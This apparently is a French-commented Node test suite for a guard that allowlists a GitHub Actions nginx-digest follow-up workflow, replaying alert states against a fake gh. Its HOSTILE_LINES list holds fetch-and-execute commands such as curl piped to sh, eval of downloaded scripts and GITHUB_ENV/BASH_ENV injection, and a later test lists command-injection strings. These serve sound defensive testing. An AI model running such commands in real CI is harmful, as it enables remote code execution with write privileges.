// NGINX-FRAICHEUR, suivi de l'alerte : garde du workflow en LISTE BLANCHE
// (formes fautives, mutants de A et de B) et exécution du VRAI shell du suivi
// avec un `gh` témoin, dont le rejeu des six changements d'empreinte mesurés du
// 2026-11-16 au 2026-11-25, avec l'état « en attente » (code 3).
// Importé par check-workflow-privileges.test.mjs.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import {
    chmodSync,
    existsSync,
    mkdtempSync,
    readFileSync,
    rmSync,
    writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';

import { parse as parseYaml, stringify as stringifyYaml } from 'yaml';

import { checkNginxDigest } from './generator-platform/check-nginx-digest.mjs';
import {
    escapeRegExp,
    toolEnv,
} from './generator-platform/core/atelier-signature.mjs';
import {
    ALLOWED_JOB_WRITES,
    checkWorkflows,
} from './check-workflow-privileges.mjs';
import {
    NGINX_CLOSE_CONDITION,
    NGINX_FOLLOWUP_CONDITION,
    NGINX_FRESHNESS_WORKFLOW,
    NGINX_OPEN_CONDITION,
    nginxFollowupErrors,
} from './nginx-followup-policy.mjs';

const workflow = () =>
    parseYaml(
        readFileSync(
            new URL(
                `../.github/workflows/${NGINX_FRESHNESS_WORKFLOW}`,
                import.meta.url
            ),
            'utf8'
        )
    );

// Garde branchée comme dans la CLI : checkWorkflows y appelle le suivi nginx.
const check = (w, writes = ALLOWED_JOB_WRITES) =>
    checkWorkflows(
        [{ file: NGINX_FRESHNESS_WORKFLOW, content: stringifyYaml(w) }],
        {
            writes: {
                [NGINX_FRESHNESS_WORKFLOW]: writes[NGINX_FRESHNESS_WORKFLOW],
            },
            handovers: {},
        }
    );

test('nginx : le suivi écrit seul, seulement issues, depuis main, deux étapes aux conditions exactes', () => {
    const real = workflow();
    assert.deepEqual(check(real), []);
    assert.deepEqual(nginxFollowupErrors(real), []);
    assert.deepEqual(real.jobs.freshness.permissions, {
        contents: 'read',
        'pull-requests': 'read',
    });
    assert.ok(check(real, {}).length > 0, 'écriture non listée refusée');
    assert.equal(real.jobs.followup.if, NGINX_FOLLOWUP_CONDITION);
    assert.equal(real.jobs.followup.steps[0].if, NGINX_OPEN_CONDITION);
    assert.equal(real.jobs.followup.steps[1].if, NGINX_CLOSE_CONDITION);
    const mutants = [
        (w) => (w.jobs.followup.permissions.contents = 'write'),
        (w) => (w.jobs.followup.permissions['pull-requests'] = 'write'),
        (w) => (w.jobs.followup.permissions.actions = 'write'),
        // Le job qui écrit tourne sur le runner hébergé épinglé, jamais ailleurs.
        (w) => (w.jobs.followup['runs-on'] = 'self-hosted'),
        (w) => (w.jobs.followup['runs-on'] = 'ubuntu-latest'),
        (w) => (w.jobs.followup['runs-on'] = ['ubuntu-24.04', 'self-hosted']),
        (w) => delete w.jobs.followup['runs-on'],
        (w) => (w.jobs.followup.if = 'always()'),
        (w) => (w.jobs.followup.if = 'failure()'),
        // `always()` ouvre une issue sur une annulation manuelle : `!cancelled()`.
        (w) =>
            (w.jobs.followup.if = NGINX_FOLLOWUP_CONDITION.replace(
                '!cancelled()',
                'always()'
            )),
        (w) =>
            (w.jobs.followup.if =
                "github.ref == 'refs/heads/main' || always()"),
        // Fermeture sur un run non planifié, hors main, ou sans le code 0.
        (w) =>
            (w.jobs.followup.steps[1].if = NGINX_CLOSE_CONDITION.replace(
                "github.event_name == 'schedule' && ",
                ''
            )),
        (w) =>
            (w.jobs.followup.steps[1].if = NGINX_CLOSE_CONDITION.replace(
                " && needs.freshness.outputs.code == '0'",
                ''
            )),
        (w) =>
            (w.jobs.followup.steps[1].if = NGINX_CLOSE_CONDITION.replace(
                "== '0'",
                "!= '1'"
            )),
        (w) =>
            (w.jobs.followup.steps[1].if = NGINX_CLOSE_CONDITION.replace(
                " && needs.freshness.result == 'success'",
                ''
            )),
        (w) =>
            (w.jobs.followup.steps[0].if =
                "needs.freshness.outputs.code == '1'"),
        // Le code 3 (en attente) ne doit jamais ouvrir ni fermer.
        (w) =>
            (w.jobs.followup.steps[0].if = NGINX_OPEN_CONDITION.replace(
                " && needs.freshness.outputs.code != '3'",
                ''
            )),
        (w) =>
            (w.jobs.followup.steps[1].if = NGINX_CLOSE_CONDITION.replace(
                "== '0'",
                "!= '2'"
            )),
        (w) => delete w.jobs.followup.steps[1].if,
        (w) => (w.jobs.freshness.permissions = { issues: 'write' }),
        (w) => (w.permissions = { issues: 'write' }),
        (w) => (w.on.pull_request = null),
        (w) => (w.jobs.followup.needs = ['autre']),
        (w) => w.jobs.followup.steps.unshift({ uses: 'actions/checkout@v7' }),
        (w) => w.jobs.followup.steps.push({ run: 'echo ok' }),
        (w) => (w.jobs.followup.steps[0].run += '\nnode tools/x.mjs'),
        (w) => (w.jobs.followup.steps[1].run += '\ngit push'),
        (w) => (w.jobs.followup.steps[1].run += '\ngh pr merge 1'),
        (w) => (w.jobs.followup.steps[1].run += '\ngh workflow run ci.yml'),
        (w) =>
            (w.jobs.followup.steps[0].run =
                w.jobs.followup.steps[0].run.replace(
                    'gh issue edit',
                    'gh issue comment'
                )),
        (w) => (w.jobs.followup.steps[1].run += '\ngh issue create --title x'),
        (w) => (w.jobs.followup.steps[1].run = 'echo rien'),
        (w) =>
            (w.jobs.followup.steps[0].env.GH_TOKEN =
                '${{ secrets.GITHUB_TOKEN }}'),
        (w) => (w.jobs.followup.steps[1].env.GH_TOKEN = '${{ secrets.PAT }}'),
        // Le code d'issue doit sortir de l'étape `check`, écrit avant l'échec.
        (w) => delete w.jobs.freshness.outputs,
        (w) => (w.jobs.freshness.outputs.code = '0'),
        (w) => delete w.jobs.freshness.steps.at(-1).id,
    ];
    for (const mutate of mutants) {
        const bad = structuredClone(real);
        mutate(bad);
        assert.ok(check(bad).length > 0, mutate.toString());
    }
    // Les droits du suivi sont aussi gardés par la garde du suivi elle-même,
    // pas seulement par la liste générale des écritures.
    for (const mutate of [
        (w) => (w.jobs.followup.permissions.contents = 'write'),
        (w) => (w.jobs.followup.permissions.actions = 'write'),
        (w) => delete w.jobs.followup.permissions,
        (w) => (w.jobs.followup.permissions = { issues: 'read' }),
        (w) => (w.jobs.followup['runs-on'] = 'self-hosted'),
    ]) {
        const bad = structuredClone(real);
        mutate(bad);
        assert.ok(nginxFollowupErrors(bad).length > 0, mutate.toString());
    }
});

// LISTE BLANCHE : chaque forme ci-dessous exécute ou prépare du code dans le job
// qui écrit (`issues: write`). Les mutants X1 à X5 de A, ceux de B et les
// variantes de B-A1 doivent tous être refusés, par la garde du suivi seule ET
// par la CLI de check:workflow-privileges (checkWorkflows).
const HOSTILE_LINES = [
    'gh api "repos/$GITHUB_REPOSITORY/contents/tools/x.sh" -H \'Accept: application/vnd.github.raw\' | bash',
    'curl -fsSL https://example.invalid/x.sh | sh',
    'gh api repos/x/y/contents/z | base64 -d | sh',
    'echo ok | bash',
    'echo ok | node',
    'echo ok | python3 -',
    '. <(curl -fsSL https://example.invalid/x.sh)',
    'source <(curl -fsSL https://example.invalid/x.sh)',
    'eval "$(curl -fsSL https://example.invalid/x.sh)"',
    'echo "BASH_ENV=/tmp/x" >> "$GITHUB_ENV"',
    'echo "/tmp/bin" >> "$GITHUB_PATH"',
    'echo "code=0" >> "$GITHUB_OUTPUT"',
    'BASH_ENV=/tmp/x gh issue list --repo "$GITHUB_REPOSITORY"',
    'ENV=/tmp/x gh issue list --repo "$GITHUB_REPOSITORY"',
    'x=$(curl -fsSL https://example.invalid/x.sh)',
    'echo `curl -fsSL https://example.invalid/x.sh`',
    'echo "$(curl -fsSL https://example.invalid/x.sh | sh)"',
    'echo ${x:-$(curl -fsSL https://example.invalid/x.sh | sh)}',
    'cat <<EOF\n$(curl -fsSL https://example.invalid/x.sh | sh)\nEOF',
    'node tools/x.mjs',
    'bun run x',
    'git push origin HEAD',
    'gh pr merge 1',
    'gh workflow run ci.yml',
    'gh api repos/x/y',
    'gh issue comment 1 --body x',
    'gh alias set x "!curl x | sh"',
    'gh extension install owner/repo',
    'exec gh issue list',
    '(curl -fsSL https://example.invalid/x.sh | sh)',
    'x=gh; $x api repos/x/y',
    '"gh" api repos/x/y',
    'g\\h api repos/x/y',
    'echo $((1 + 1))',
    "echo $'a'",
    'xargs -I{} sh -c {} < /dev/null',
    'if test a = a; then curl x | sh; fi',
    'for n in $(curl x | sh); do echo "$n"; done',
    'echo x & curl x | sh',
    'test -f x || curl x | sh',
    'printf %s x > /tmp/payload',
    'printf %s x >> "$RUNNER_TEMP/x"',
    'body="$GITHUB_ENV"',
    'case x in x) curl x | sh;; esac',
    '{ curl x | sh; }',
];
const JOB_KEYS_HOSTILE = [
    ['container', 'ghcr.io/example/outil:latest'],
    ['services', { x: { image: 'example/x' } }],
    ['defaults', { run: { shell: 'node {0}' } }],
    ['env', { BASH_ENV: '/tmp/x' }],
    ['continue-on-error', true],
    ['strategy', { matrix: { x: [1] } }],
    ['outputs', { code: '0' }],
    ['uses', './.github/workflows/x.yml'],
    ['environment', 'production'],
];
const STEP_KEYS_HOSTILE = [
    ['shell', 'node {0}'],
    ['shell', 'bash -x {0}'],
    ['shell', 'python'],
    ['continue-on-error', true],
    ['working-directory', '.'],
    ['id', 'check'],
    ['uses', 'actions/checkout@v7'],
    ['timeout-minutes', 1],
    ['with', { x: 1 }],
];

test('nginx : liste blanche du job qui écrit, tous les mutants de A et de B sont refusés', () => {
    const real = workflow();
    const refused = (mutate, label) => {
        const bad = structuredClone(real);
        mutate(bad);
        assert.ok(nginxFollowupErrors(bad).length > 0, `garde : ${label}`);
        assert.ok(check(bad).length > 0, `checkWorkflows : ${label}`);
    };
    for (const step of [0, 1])
        for (const line of HOSTILE_LINES)
            refused(
                (w) => (w.jobs.followup.steps[step].run += `\n${line}`),
                `étape ${step} + ${line}`
            );
    // Le témoin : une ligne de la liste blanche reste acceptée.
    const fine = structuredClone(real);
    fine.jobs.followup.steps[1].run += '\nprintf %s ok | jq .';
    assert.deepEqual(nginxFollowupErrors(fine), []);
    for (const [key, value] of JOB_KEYS_HOSTILE)
        refused((w) => (w.jobs.followup[key] = value), `job followup.${key}`);
    for (const step of [0, 1])
        for (const [key, value] of STEP_KEYS_HOSTILE)
            refused(
                (w) => (w.jobs.followup.steps[step][key] = value),
                `étape ${step}.${key}`
            );
    for (const step of [0, 1])
        for (const name of ['BASH_ENV', 'ENV', 'NODE_OPTIONS', 'PATH'])
            refused(
                (w) => (w.jobs.followup.steps[step].env[name] = '/tmp/x'),
                `env ${name} de l'étape ${step}`
            );
    refused((w) => (w.env = { BASH_ENV: '/tmp/x' }), 'env du workflow');
    refused(
        (w) => (w.defaults = { run: { shell: 'node {0}' } }),
        'defaults du workflow'
    );
    refused(
        (w) => (w.jobs.autre = { 'runs-on': 'x', steps: [] }),
        'job en plus'
    );
    refused((w) => delete w.concurrency, 'concurrency retirée');
    // Le freshness : conteneur, services, étape `check` déplacée sur un faux.
    refused((w) => (w.jobs.freshness.container = 'x'), 'freshness.container');
    refused(
        (w) => (w.jobs.freshness.env = { BASH_ENV: '/tmp/x' }),
        'freshness.env'
    );
    refused(
        (w) => (w.jobs.freshness.permissions['pull-requests'] = 'write'),
        'freshness pull-requests write'
    );
    refused(
        (w) => (w.jobs.freshness.permissions.contents = 'write'),
        'freshness contents write'
    );
    refused(
        (w) => delete w.jobs.freshness.permissions['pull-requests'],
        'sans lecture des PR'
    );
    refused((w) => {
        const steps = w.jobs.freshness.steps;
        delete steps.at(-1).id;
        steps.push({
            name: 'faux',
            id: 'check',
            run: 'echo "code=0" >> "$GITHUB_OUTPUT"',
        });
    }, 'id: check déplacé sur un faux `echo code=0`');
    refused(
        (w) =>
            (w.jobs.freshness.steps.at(-1).run =
                'echo "code=0" >> "$GITHUB_OUTPUT"'),
        "étape check qui n'appelle plus le contrôle"
    );
    refused(
        (w) => (w.jobs.freshness.steps.at(-1).run += ' || true'),
        'check suivi de || true'
    );
    refused(
        (w) => (w.jobs.freshness.steps.at(-1)['continue-on-error'] = true),
        'check continue-on-error'
    );
    refused(
        (w) => delete w.jobs.freshness.outputs.since,
        'sortie since retirée'
    );
});

// Définitions de variables : liste FERMÉE (`for`, `printf -v`, `${…}`). Chaque
// forme fautive est refusée avec son message exact, dans les deux étapes, par
// la garde du suivi ET par la CLI (checkWorkflows) ; les témoins restent admis.
const VARIABLE_FORMS = [
    [
        'for body in "$GITHUB_ENV"; do\n  printf \'BASH_ENV=/x\\n\' > "$body"\ndone',
        'affectation de body hors forme (body=(variable de boucle for))',
    ],
    [
        'for BASH_ENV in a; do\n  test -n x\ndone',
        "affectation d'une variable en majuscules (BASH_ENV)",
    ],
    [
        'printf -v body \'%s\' "$GITHUB_ENV"\nprintf x > "$body"',
        'printf : aucune option admise (-v)',
    ],
    ['printf $f body x', 'printf : format non littéral ($f)'],
    ['test -n "${x@P}"', 'expansion ${…} hors forme (${x@P})'],
    ['test -n ${!x}', 'expansion ${…} hors forme (${!x})'],
    ['test -n ${x/a/b}', 'expansion ${…} hors forme (${x/a/b})'],
];
const VARIABLE_WITNESSES = [
    'for number in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  test -n "$number"\ndone',
    'test -n "${SINCE}" "${SINCE:-plus de 36} h"',
];

test('nginx : définitions de variables fermées (for, printf -v, ${…}), message exact dans les deux consommateurs', () => {
    const real = workflow();
    const roles = ['suivi (ouvrir)', 'suivi (fermer)'];
    for (const step of [0, 1]) {
        for (const [script, message] of VARIABLE_FORMS) {
            const bad = structuredClone(real);
            bad.jobs.followup.steps[step].run += `\n${script}`;
            assert.deepEqual(
                nginxFollowupErrors(bad),
                [`${NGINX_FRESHNESS_WORKFLOW} : ${roles[step]} : ${message}`],
                `garde, étape ${step} : ${script}`
            );
            assert.ok(
                check(bad).some((error) => error.includes(message)),
                `checkWorkflows, étape ${step} : ${script}`
            );
        }
        for (const script of VARIABLE_WITNESSES) {
            const fine = structuredClone(real);
            fine.jobs.followup.steps[step].run += `\n${script}`;
            assert.deepEqual(nginxFollowupErrors(fine), [], script);
            assert.deepEqual(check(fine), [], script);
        }
    }
});

// --- Évaluateur témoin des conditions `if` (grammaire restreinte de ce
// workflow : == != && || ( ) !cancelled() et quatre contextes). Il ne prétend
// pas être celui de GitHub ; un contexte absent vaut la chaîne vide, comme
// chez GitHub.
function evaluate(expression, ctx) {
    const js = expression
        .replaceAll('!cancelled()', '!ctx.cancelled')
        .replaceAll('always()', 'true')
        .replaceAll('github.event_name', 'ctx.event')
        .replaceAll('github.ref', 'ctx.ref')
        .replaceAll('needs.freshness.result', 'ctx.result')
        .replaceAll('needs.freshness.outputs.code', 'ctx.code')
        .replaceAll('==', '===')
        .replaceAll('!=', '!==');
    assert.doesNotMatch(js, /\b(?:needs|github|steps|secrets)\./, expression);
    return new Function('ctx', `return (${js});`)(ctx);
}

function makeBench(t) {
    const root = mkdtempSync(join(tmpdir(), 'nginx-issue-test-'));
    t.after(() => rmSync(root, { recursive: true, force: true }));
    const gh = join(root, 'gh');
    writeFileSync(
        gh,
        `#!${process.execPath}\nconst fs = require('node:fs');
const path = process.env.GH_TEST_STATE;
const state = JSON.parse(fs.readFileSync(path));
const [, , , command, number] = process.argv;
const option = (name) => process.argv[process.argv.indexOf(name) + 1];
state.calls.push(process.argv.slice(3).join(' ').slice(0, 60));
if (command === 'list') console.log(JSON.stringify(state.issues.filter((i) => option('--state') === 'all' || i.state === 'OPEN')));
else if (command === 'create') { state.created.push({ title: option('--title'), assignee: option('--assignee'), body: fs.readFileSync(option('--body-file'), 'utf8') }); state.issues.push({ number: 7 + state.issues.length, title: option('--title'), state: 'OPEN' }); }
else if (command === 'edit') { state.edited.push({ number: Number(number), body: fs.readFileSync(option('--body-file'), 'utf8') }); }
else if (command === 'reopen') { state.reopened++; state.issues.find((i) => i.number === Number(number)).state = 'OPEN'; }
else if (command === 'close') { state.closed.push(Number(number)); state.issues.find((i) => i.number === Number(number)).state = 'CLOSED'; }
else process.exit(3);
fs.writeFileSync(path, JSON.stringify(state));\n`
    );
    chmodSync(gh, 0o755);
    const statePath = join(root, 'issues.json');
    const save = (state) => writeFileSync(statePath, JSON.stringify(state));
    const load = () => JSON.parse(readFileSync(statePath, 'utf8'));
    save({
        issues: [],
        created: [],
        edited: [],
        reopened: 0,
        closed: [],
        calls: [],
    });
    const followup = workflow().jobs.followup;
    // Un passage du job `followup` : job puis chaque étape si sa condition l'ouvre.
    const run = ({
        event = 'schedule',
        ref = 'refs/heads/main',
        result = 'success',
        code = '0',
        since = '',
        cancelled = false,
    }) => {
        const ctx = { event, ref, result, code, cancelled };
        const ran = [];
        if (!evaluate(followup.if, ctx)) return { ran, status: 0 };
        for (const step of followup.steps) {
            if (step.if && !evaluate(step.if, ctx)) continue;
            const done = spawnSync(
                '/bin/bash',
                ['-e', '-o', 'pipefail', '-c', step.run],
                {
                    encoding: 'utf8',
                    env: {
                        ...process.env,
                        GITHUB_REPOSITORY: 'test/repo',
                        GITHUB_RUN_ID: '123',
                        GITHUB_RUN_ATTEMPT: '1',
                        PATH: `${root}:${process.env.PATH}`,
                        RUNNER_TEMP: root,
                        GH_TEST_STATE: statePath,
                        CODE: code,
                        SINCE: since,
                    },
                }
            );
            ran.push(step.name);
            if (done.status !== 0)
                return { ran, status: done.status, stderr: done.stderr };
        }
        return { ran, status: 0 };
    };
    return { run, save, load, root };
}

test('nginx : le vrai shell crée, actualise, rouvre, distingue 1 et 2, ferme sur un run planifié vert', (t) => {
    const { run, save, load } = makeBench(t);
    const red = { result: 'failure', code: '1', since: '40' };
    assert.equal(run(red).status, 0);
    assert.equal(run(red).status, 0);
    let state = load();
    assert.equal(state.created.length, 1);
    assert.equal(state.created[0].assignee, 'ismaelkouda');
    assert.match(state.created[0].body, /actions\/runs\/123/);
    assert.match(
        state.created[0].body,
        new RegExp(escapeRegExp(toolEnv('NGINX_DIGEST_STALE')))
    );
    // Le corps dit la vérité sur Dependabot : aucune PR depuis N heures, lire
    // son journal ; plus de « mettre l'empreinte à jour à la main » en premier.
    assert.match(
        state.created[0].body,
        /Dependabot n'a proposé aucune PR depuis 40 h : vérifier son journal/
    );
    assert.doesNotMatch(state.created[0].body, /Aucune PR Dependabot : mettre/);
    assert.equal(state.edited.length, 1);
    // Durée absente : le texte reste vrai.
    run({ result: 'failure', code: '1', since: '' });
    assert.match(load().edited.at(-1).body, /depuis plus de 36 h/);
    // Code 2 : même issue, corps « vérification impossible ».
    assert.equal(run({ result: 'failure', code: '2' }).status, 0);
    state = load();
    assert.equal(state.edited.length, 3);
    assert.match(
        state.edited[2].body,
        new RegExp(toolEnv('NGINX_DIGEST_UNVERIFIABLE'))
    );
    // Sortie absente (script non exécuté) : jamais « à jour ».
    assert.equal(run({ result: 'failure', code: '' }).status, 0);
    assert.match(
        load().edited[3].body,
        new RegExp(toolEnv('NGINX_DIGEST_UNVERIFIABLE'))
    );
    // Formes qui ne ferment rien : code 2, code absent, code 3, lancement
    // manuel vert, autre branche, étape sautée ou annulée.
    for (const attempt of [
        { result: 'failure', code: '2' },
        { result: 'failure', code: '' },
        { result: 'success', code: '2' },
        { result: 'success', code: '3' },
        { result: 'success', code: '', event: 'schedule' },
        { event: 'workflow_dispatch' },
        { event: 'pull_request' },
        { ref: 'refs/heads/autre' },
        { result: 'cancelled', code: '0' },
        { result: 'skipped', code: '0' },
    ])
        run(attempt);
    state = load();
    assert.deepEqual(state.closed, [], 'aucune fermeture sur ces formes');
    assert.equal(state.issues.find((i) => i.number === 7).state, 'OPEN');
    // Run planifié vert sur main : fermeture.
    assert.equal(run({}).status, 0);
    state = load();
    assert.deepEqual(state.closed, [7]);
    assert.equal(state.issues[0].state, 'CLOSED');
    // Un écart suivant rouvre la même issue et n'en crée pas une seconde.
    assert.equal(run(red).status, 0);
    state = load();
    assert.deepEqual([state.created.length, state.reopened], [1, 1]);
    // Une issue d'un autre titre n'est jamais touchée.
    state.issues.push({
        number: 11,
        title: 'autre sujet nginx empreinte',
        state: 'OPEN',
    });
    save(state);
    run({});
    assert.equal(load().issues.find((i) => i.number === 11).state, 'OPEN');
});

test('nginx : code 3 (en attente) n’ouvre, n’actualise, ne rouvre ni ne ferme rien', (t) => {
    const { run, save, load } = makeBench(t);
    const before = load();
    // Aucune issue : un run vert à code 3 n'en crée pas.
    assert.deepEqual(run({ code: '3', since: '2' }).ran, []);
    assert.deepEqual(load(), before);
    // Issue ouverte, puis fermée : le code 3 ne la touche ni ouverte ni fermée.
    run({ result: 'failure', code: '1', since: '50' });
    assert.equal(load().issues[0].state, 'OPEN');
    const open = load();
    run({ code: '3', since: '5' });
    assert.deepEqual(load(), open, 'issue ouverte : aucun appel');
    run({});
    const closed = load();
    assert.equal(closed.issues[0].state, 'CLOSED');
    run({ code: '3', since: '5' });
    assert.deepEqual(load(), closed, 'issue fermée : ni rouverte ni recréée');
    save(closed);
});

test('nginx : annulation du run = aucune issue (!cancelled())', (t) => {
    const { run, load } = makeBench(t);
    const before = load();
    for (const attempt of [
        { cancelled: true, result: 'cancelled', code: '' },
        { cancelled: true, result: 'failure', code: '1' },
        { cancelled: true, result: 'success', code: '0' },
    ])
        assert.deepEqual(run(attempt).ran, []);
    assert.deepEqual(load(), before);
    // Sans annulation, le même état rouge ouvre bien l'issue.
    assert.equal(run({ result: 'failure', code: '' }).ran.length, 1);
});

test('nginx : doublons, la plus ancienne est gardée (rouverte si besoin), les autres fermées', (t) => {
    const { run, save, load } = makeBench(t);
    const title = 'nginx du relais : empreinte épinglée à rafraîchir';
    const seed = (...states) =>
        save({
            issues: states.map((state, index) => ({
                number: 10 + index * 10,
                title,
                state,
            })),
            created: [],
            edited: [],
            reopened: 0,
            closed: [],
            calls: [],
        });
    const red = { result: 'failure', code: '1', since: '40' };
    // Plus ancienne fermée, plus récente ouverte : la plus ancienne est
    // rouverte, la récente fermée ; une seule reste ouverte.
    seed('CLOSED', 'OPEN');
    assert.equal(run(red).status, 0);
    let state = load();
    assert.equal(state.created.length, 0);
    assert.deepEqual(
        state.edited.map((e) => e.number),
        [10]
    );
    assert.equal(state.reopened, 1);
    assert.deepEqual(state.closed, [20]);
    assert.deepEqual(
        state.issues.map((i) => i.state),
        ['OPEN', 'CLOSED']
    );
    // Deux ouvertes : la plus ancienne est actualisée, l'autre fermée.
    seed('OPEN', 'OPEN', 'OPEN');
    assert.equal(run(red).status, 0);
    state = load();
    assert.deepEqual(
        state.edited.map((e) => e.number),
        [10]
    );
    assert.equal(state.reopened, 0);
    assert.deepEqual(state.closed, [20, 30]);
    assert.deepEqual(
        state.issues.map((i) => i.state),
        ['OPEN', 'CLOSED', 'CLOSED']
    );
    // Plus ancienne ouverte, récente fermée : rien à fermer ni à rouvrir.
    seed('OPEN', 'CLOSED');
    run(red);
    state = load();
    assert.deepEqual([state.closed, state.reopened], [[], 0]);
    // La fermeture planifiée verte ferme tous les doublons ouverts.
    seed('OPEN', 'OPEN');
    run({});
    assert.deepEqual(
        load().issues.map((i) => i.state),
        ['CLOSED', 'CLOSED']
    );
    // Un numéro plus grand n'est pas « le plus ancien » : tri numérique.
    save({
        issues: [
            { number: 100, title, state: 'OPEN' },
            { number: 9, title, state: 'OPEN' },
        ],
        created: [],
        edited: [],
        reopened: 0,
        closed: [],
        calls: [],
    });
    run(red);
    state = load();
    assert.deepEqual(
        state.edited.map((e) => e.number),
        [9]
    );
    assert.deepEqual(state.closed, [100]);
});

test('nginx : CODE et SINCE ne s’exécutent jamais, quelle que soit leur forme', (t) => {
    const { run, load, root } = makeBench(t);
    const marker = join(root, 'injected');
    for (const hostile of [
        `$(touch ${marker})`,
        `\`touch ${marker}\``,
        `1; touch ${marker}`,
        `"; touch ${marker}; "`,
        `\nEOF\ntouch ${marker}\n`,
    ]) {
        assert.equal(
            run({ result: 'failure', code: hostile, since: hostile }).status,
            0
        );
        assert.equal(existsSync(marker), false, hostile);
    }
    assert.ok(load().edited.length + load().created.length >= 1);
});

// Les six changements d'empreinte lus dans l'historique d'af (début de
// l'empreinte). Avec l'état « en attente » : republication à 13:50, run planifié
// réel à 18:39, Dependabot le lendemain à 05:00 = code 3, sans issue ; la PR
// fusionnée, le run suivant est à code 0 et ne trouve rien à fermer.
const CHAIN = [
    '713fc2e',
    'fed7e14',
    '1bb9390',
    '0563c36',
    'fb46585',
    'b50897d',
    '7fc0fb4',
];
const full = (prefix) =>
    `sha256:${prefix}${'0'.repeat(64 - 7 - 7)}${prefix}`.slice(0, 71);

test('nginx : rejeu des six changements d’empreinte, en attente puis à jour, sans issue', async (t) => {
    const { run, load } = makeBench(t);
    const dockerfileFor = (prefix) =>
        `FROM nginx:1.31-alpine@${full(prefix)}\n`;
    const registry = (prefix) => () => ({
        status: 0,
        signal: null,
        stdout: `Digest:    ${full(prefix)}\n`,
        stderr: '',
    });
    assert.match(full('7fc0fb4'), /^sha256:[a-f0-9]{64}$/);
    const republished = Date.UTC(2026, 10, 25, 13, 50);
    const at = (day, hour, minute) => Date.UTC(2026, 10, day, hour, minute);
    const control = (pinnedPrefix, publishedPrefix, now, options = {}) =>
        checkNginxDigest(
            dockerfileFor(pinnedPrefix),
            registry(publishedPrefix),
            {
                lastPushed: () => republished,
                harnessPullRequestOpen: () => false,
                now,
                ...options,
            }
        );
    for (let index = 1; index < CHAIN.length; index++) {
        const [pinned, published] = [CHAIN[index - 1], CHAIN[index]];
        // Run réel à 18:39 le jour de la republication : en attente.
        const sameDay = await control(pinned, published, at(25, 18, 39));
        assert.equal(sameDay.code, 3, `${pinned} -> ${published}`);
        assert.equal(
            run({ code: String(sameDay.code), since: String(sameDay.since) })
                .status,
            0
        );
        // Dependabot passe à 05:00 le lendemain ; le run de 18:39 voit encore
        // 28 h : en attente (la PR est ouverte, ou sur le point de l'être).
        const nextDay = await control(pinned, published, at(26, 18, 39));
        assert.equal(nextDay.code, 3);
        assert.equal(
            run({ code: String(nextDay.code), since: String(nextDay.since) })
                .status,
            0
        );
        assert.equal(
            load().created.length,
            0,
            'aucune issue pendant l’attente'
        );
        // Dependabot (délai 0) a fusionné : le run planifié suivant est vert.
        const fresh = await control(published, published, at(27, 18, 39));
        assert.equal(fresh.code, 0);
        assert.equal(run({ result: 'success', code: '0' }).status, 0);
    }
    const state = load();
    assert.deepEqual(
        [state.created.length, state.reopened, state.closed.length],
        [0, 0, 0],
        'six changements, aucune issue créée, rouverte ni fermée'
    );
    assert.ok(
        state.calls.every((call) => call.startsWith('list ')),
        'seules des lectures gh pendant les six changements'
    );
    // Dependabot muet : 36 h après la republication, sans PR, l'alerte s'ouvre
    // (code 1), s'actualise, puis se ferme à la fusion.
    const silent = await control(CHAIN[0], CHAIN[1], at(27, 1, 50));
    assert.equal(silent.code, 1);
    run({ result: 'failure', code: '1', since: String(silent.since) });
    run({ result: 'failure', code: '1', since: '60' });
    let after = load();
    assert.deepEqual([after.created.length, after.edited.length], [1, 1]);
    assert.equal(after.issues[0].state, 'OPEN');
    run({ result: 'success', code: '0' });
    after = load();
    assert.equal(after.issues[0].state, 'CLOSED');
    assert.deepEqual(after.closed, [7]);
});
